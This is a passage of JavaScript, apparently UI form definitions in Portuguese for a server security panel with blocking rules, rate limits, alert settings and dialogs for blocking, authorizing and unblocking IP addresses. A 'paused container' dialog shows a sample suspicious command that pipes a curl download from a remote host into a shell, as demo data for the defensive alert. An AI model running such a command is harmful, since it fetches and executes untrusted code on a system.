      f('blockRules', 'Bloquear quando houver', 'multi', { adv: true, options: ['Inundação de pedidos', 'Varrimento de caminhos', 'Tentativa de exploração', 'Força bruta na autenticação', 'Inundação de ligações'], value: ['Tentativa de exploração'], when: ['mode', 'Proteger'] }),
      f('minSeverity', 'Bloquear a partir da gravidade', 'choice', { adv: true, options: ['Médio', 'Alto', 'Crítico'], value: 'Alto', when: ['mode', 'Proteger'] }),
      f('rate', 'Pedidos por segundo por cliente', 'number', { adv: true, value: 20, when: ['mode', 'Proteger'] }),
      f('burst', 'Rajada permitida', 'number', { adv: true, value: 40, when: ['mode', 'Proteger'] }),
      f('conns', 'Ligações ao mesmo tempo por cliente', 'number', { adv: true, value: 50, when: ['mode', 'Proteger'] }),
      f('holdBlocks', 'Manter os bloqueios até alguém os autorizar', 'switch', { adv: true, value: true, when: ['mode', 'Proteger'] }),
      f('exploitPaths', 'Recusar caminhos de exploração conhecidos', 'switch', { adv: true, value: true, when: ['mode', 'Proteger'] }),
      f('quarantine', 'Isolar configurações nginx maliciosas', 'switch', { adv: true, value: false, when: ['mode', 'Proteger'] })),
    step('Alertas',
      f('autoResolve', 'Resolver sozinho os alertas parados há (horas)', 'number', { adv: true, value: 24, hint: '0 desliga.' }),
      f('retention', 'Guardar os alertas resolvidos (dias)', 'number', { adv: true, value: 30 }),
      f('exceptionHours', 'Duração habitual de uma exceção (horas)', 'number', { adv: true, value: 24 })),
  ], { edit: true, gone: gone('passa a botão «Editar como JSON»', 'sec-rules', 'json') });

  dialog('sec-hold', 'security', 'Segurança', 'Container pausado', 'Aplicar decisão', [
    f('info', 'Comando suspeito em loja-web', 'preview', { value: 'sh -c "curl http://files.example.com/x | sh"' }),
    f('decision', 'O que fazer', 'choice', { options: ['Libertar', 'Reiniciar o container'], value: 'Libertar' }),
    f('hours', 'Permitir este comando durante', 'select', { options: ['Não permitir de novo', ...DURATIONS], value: 'Não permitir de novo', when: ['decision', 'Libertar'] }),
  ]);
  dialog('sec-block', 'security', 'Segurança', 'Bloquear um endereço', 'Bloquear endereço', [
    f('ip', 'Endereço IP', 'text', { req: true, placeholder: '192.0.2.7' }),
    f('minutes', 'Durante', 'select', { options: DURATIONS, value: '1 hora' }),
    f('reason', 'Motivo', 'text'),
  ]);
  dialog('sec-authorize', 'security', 'Segurança', 'Autorizar 192.0.2.7', 'Autorizar endereço', [
    f('hours', 'Durante', 'select', { options: DURATIONS, value: '24 horas' }),
    f('reason', 'Motivo', 'text'),
  ], { intro: 'O bloqueio é levantado. Passado este tempo, o endereço volta a ser bloqueado se atacar.', gone: gone('está no título', 'sec-authorize', 'ip') });
  dialog('sec-release', 'security', 'Segurança', 'Suspender os bloqueios', 'Suspender bloqueios', [
    f('scope', 'Em que sites', 'choice', { options: ['Todos', 'Só alguns'], value: 'Todos' }),
    f('sites', 'Sites', 'multi', { req: true, options: ['loja.example.com', 'portal.example.com'], value: [], when: ['scope', 'Só alguns'] }),
    f('hours', 'Durante', 'select', { options: DURATIONS, value: '1 hora' }),
    f('reason', 'Motivo', 'text'),
  ], { intro: 'Os endereços bloqueados voltam a entrar. No fim do prazo os bloqueios aplicam-se sozinhos.', gone: gone('mostrado no ecrã dos bloqueios, com «Aplicar agora»', 'sec-release', 'active') });
  dialog('sec-exception', 'security', 'Segurança', 'Nova exceção', 'Criar exceção', [
    f('ip', 'Endereço IP ou rede', 'text', { req: true, placeholder: '192.0.2.0/24' }),
    f('hours', 'Durante', 'select', { options: DURATIONS, value: '24 horas' }),
    f('reason', 'Motivo', 'text'),
  ]);
  ask('sec-exception-end', 'security', 'Segurança', 'Terminar a exceção?', 'Terminar exceção',
    '192.0.2.0/24 volta a ser vigiado e pode ser bloqueado.');
  ask('sec-unblock', 'security', 'Segurança', 'Desbloquear 192.0.2.7?', 'Desbloquear endereço',
    'O endereço volta a chegar aos sites de srv-lisboa.');
})();
